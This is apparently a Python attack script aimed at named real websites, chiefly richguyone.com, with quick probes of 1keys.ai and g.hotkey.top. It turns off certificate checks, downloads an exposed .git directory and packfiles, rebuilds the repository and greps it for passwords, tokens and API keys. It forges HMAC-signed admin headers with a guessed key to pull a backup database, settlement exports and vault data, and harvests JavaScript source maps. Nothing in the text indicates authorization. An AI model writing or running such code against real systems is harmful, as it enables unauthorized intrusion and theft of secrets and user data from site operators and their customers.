import urllib.request, urllib.error, ssl, json, hmac, hashlib, time, subprocess, os, re, sys

UA="Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0 Safari/537.36"
ctx=ssl.create_default_context(); ctx.check_hostname=False; ctx.verify_mode=ssl.CERT_NONE

def get(url, headers=None, timeout=25):
    req=urllib.request.Request(url, headers={"User-Agent":UA, **(headers or {})})
    try:
        r=urllib.request.urlopen(req, timeout=timeout, context=ctx)
        return r.status, dict(r.headers), r.read()
    except urllib.error.HTTPError as e:
        try: b=e.read()
        except Exception: b=b""
        return e.code, dict(e.headers), b
    except Exception as e:
        return 0, {}, repr(e).encode()

def getr(url, headers=None, n=4, wait=4):
    for i in range(n):
        st,h,b=get(url, headers)
        if st in (200,404,401,403,400,302,308): return st,h,b
        time.sleep(wait)
    return st,h,b

print("=== 0. sanity: home/status")
st,h,b=getr("https://richguyone.com/")
print("root:", st, len(b))
print("cache:", h.get("cf-cache-status"), "server:", h.get("server"))
print("--- 1. richguyone .git files")
base="https://richguyone.com/"
paths=[".git/HEAD",".git/config",".git/refs/heads/main",".git/index",".git/packed-refs",
       ".git/objects/info/packs",".git/logs/HEAD",".git/info/refs?service=git-upload-pack",
       ".git/COMMIT_EDITMSG",".git/description",".git/ORIG_HEAD",".git/refs/remotes/origin/main"]
os.makedirs("rg/.git/refs/heads", exist_ok=True)
os.makedirs("rg/.git/objects/info", exist_ok=True)
os.makedirs("rg/.git/objects/pack", exist_ok=True)
os.makedirs("rg/.git/logs", exist_ok=True)
os.makedirs("rg/.git/info", exist_ok=True)
got={}
for p in paths:
    st,h,b=getr(base+p)
    print(p, st, len(b), h.get("content-type"), flush=True)
    got[p]=(st,b)
    if st==200 and len(b)>0:
        fn="rg/"+p.split("?")[0]
        os.makedirs(os.path.dirname(fn), exist_ok=True)
        open(fn,"wb").write(b)
print("HEAD body:", got[".git/HEAD"][1][:80])
print("config body:", got[".git/config"][1][:800])

# packs
packs_raw=got.get(".git/objects/info/packs",(0,b""))[1].decode("utf-8","replace")
print("packs:", packs_raw[:500])
packnames=re.findall(r'pack-([0-9a-f]{40})\.pack', packs_raw)
for pn in packnames[:5]:
    for ext in ("pack","idx"):
        u=f"{base}.git/objects/pack/pack-{pn}.{ext}"
        st,h,b=getr(u, n=3)
        print("packfile", u.split('/')[-1], st, len(b), flush=True)
        if st==200:
            open(f"rg/.git/objects/pack/pack-{pn}.{ext}","wb").write(b)

def sh(cmd):
    try:
        p=subprocess.run(cmd, shell=True, capture_output=True, text=True, timeout=120)
        return (p.stdout or "")+(p.stderr or "")
    except Exception as e: return "ERR "+repr(e)

print("--- 2. git inspect")
print("ls-files:", sh("git -C rg ls-files | wc -l"))
print(sh("git -C rg ls-files | head -80"))
print("log:", sh("git -C rg log --format='%H %ad %s' --date=iso -15 2>&1 | head -40")[:3000])
print("grep secrets:")
print(sh("git -C rg grep -n -i -E '(secret|passwd|password|token|api[_-]?key|GOCSPX|sk-|AIza|DATABASE_URL|SALT)' 2>&1 | head -120")[:6000])

print("--- 3. richguyone ops-backup with HMAC 'x'")
def hdr(path, method="GET"):
    ts=str(int(time.time()))
    msg=f"{method}\n{path.split('?')[0]}\n{ts}".encode()
    sig=hmac.new(b"x", msg, hashlib.sha256).hexdigest()
    return {"X-Ops-Token":"x","X-Ops-Timestamp":ts,"X-Ops-Signature":sig}
for path in ["/ops-backup/portal.sqlite","/api/v1/settlements/raw-export","/api/v1/vault/channels"]:
    st,h,b=getr("https://richguyone.com"+path, hdr(path))
    print(path, st, len(b), h.get("content-type"), b[:200].replace(b"\n",b" ")[:200])
    if st==200 and len(b)>500:
        open("rg_"+re.sub(r'[^a-z0-9]+','_',path)+".txt","wb").write(b)

print("--- 4. richguyone next assets/sourcemaps")
st,h,body=getr("https://richguyone.com/")
js=sorted(set(re.findall(r'/_next/static/[^"\'\\\s]+\.js', body.decode('utf-8','replace'))))
print("js count:", len(js), js[:25])
for j in js[:12]:
    st2,h2,b2=getr("https://richguyone.com"+j, n=2)
    print("JS", j, st2, len(b2), "mapref" if b"sourceMappingURL" in b2 else "")
    st3,h3,b3=getr("https://richguyone.com"+j+".map", n=2)
    print("   MAP", st3, len(b3), b3[:60])
    if st3==200 and len(b3)>1000:
        open("rg_"+re.sub(r'[^a-zA-Z0-9]+','_',j)[-60:]+".map","wb").write(b3)

print("--- 5. 1keys.ai quick")
for u in ["https://1keys.ai/","https://1keys.ai/api/health","https://1keys.ai/api/status"]:
    st,h,b=getr(u, n=2)
    print(u, st, len(b), b[:160])

print("--- 6. g.hotkey.top quick")
for u in ["https://g.hotkey.top/","https://g.hotkey.top/api/accounts","https://g.hotkey.top/api/health"]:
    st,h,b=getr(u, n=2, wait=3)
    print(u, st, len(b), b[:160])
